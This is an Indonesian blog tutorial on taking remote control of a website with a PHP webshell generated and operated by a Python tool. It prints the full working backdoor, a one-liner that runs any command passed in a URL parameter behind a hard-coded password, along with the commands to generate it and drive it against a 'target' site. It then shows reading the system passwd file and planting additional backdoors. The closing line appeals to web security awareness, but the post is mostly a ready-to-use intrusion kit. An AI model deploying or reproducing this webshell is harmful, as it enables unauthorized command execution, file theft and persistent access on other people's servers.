---
title: Meremote Sebuah Website Menggunakan Backdoor (Python)
date: '2020-01-10T16:39:00+07:00'
lastmod: '2020-01-10T16:39:00+07:00'
url: /meremote-sebuah-website-menggunakan-backdoor-python/
author: Danang Avan Maulana
categories:
- Backdoor
- PHP
- Python
- Tutorial
tags: []
description: Malam lurr… udah lama nih ga nulis tutorial di blog dikarenakan sibuk kuliah hehe. Pada kesempatan kali ini…
wp_id: 2661
authors:
- dalpan
---

[![](Remote-Website-Menggunakan-Python--28Shelly-29-b93a1b.png)](Remote-Website-Menggunakan-Python--28Shelly-29-b93a1b.png)

Malam lurr… udah lama nih ga nulis tutorial di blog dikarenakan sibuk kuliah hehe. Pada kesempatan kali ini saya ingin menuliskan bagaiman cara meremote sebuah website menggunakan python, bisa dikatakan seperti weevely namun saya buat script sederhananya.

Ok langsung saja ke penjelasan, yang pertama kita install terlebih dahulu scriptnya

```
$ git clone https://github.com/tegal1337/Shelly 
$ cd Shelly 
```

Jangan lupa menginstall module python nya 

```
$ sudo pip install -r requirements.txt
```

Sekarang ke tahap eksekusi, terlebih dahulu kita buat sebuah backdoornya sebagai pintu penghubung untuk meremote web target kita

```
$ python3 shell.py -g "namashel"l -p "password"
```

[![](shelly-webshell-f457dc.png)](shelly-webshell-f457dc.png)

Apa isi dari backdoor tersebut ? Isinya adalah fungtion shell_exec(). Shell exec sendiri adalah fungsi bawaan PHP yang berfungsi untuk menjalankan perintah melalui shell dan mengembalikan output yang lengkap sebagai string. Output dari perintah atau hasil eksekusi akan bernilai NULL / Kosong jika terjadi kesalahan atau perintah tidak menghasilkan output.

```
<?php ($_GET['passwd'] == 'tegal1337') ? NULL : exit; system($_GET['c']); shell_exec($_GET['c']); ?>
```

Setelah membuat backdoor, selanjutnya kita upload pada web target kita. disini saya tidak akan menjelaskan bagaimana cara menguploadnya karena banyak sekali methode dan akan terlalu panjang jika dijelaskan. Saya anggap kita sudah menguploadnya saja.

Sekarang kita remote backdoornya dengan perintah

```
$ python3 shell.py -u "url_shell" -p tegal1337
```

[![](shelly-tegal1337-e963d5.png)](shelly-tegal1337-e963d5.png)

Selanjutnya terserah kita, contoh melihat file config passwd

[![](shelly-tegal1337-2-7d8487.png)](shelly-tegal1337-2-7d8487.png)

Membuat file backdoor baru :

[![](shelly-shell-0c74f5.png)](shelly-shell-0c74f5.png)

Mungkin itu saja yang bisa saya jelaskan..  Semoga bermanfaat nantinya dalam memahami tentang pentingnya Web Security
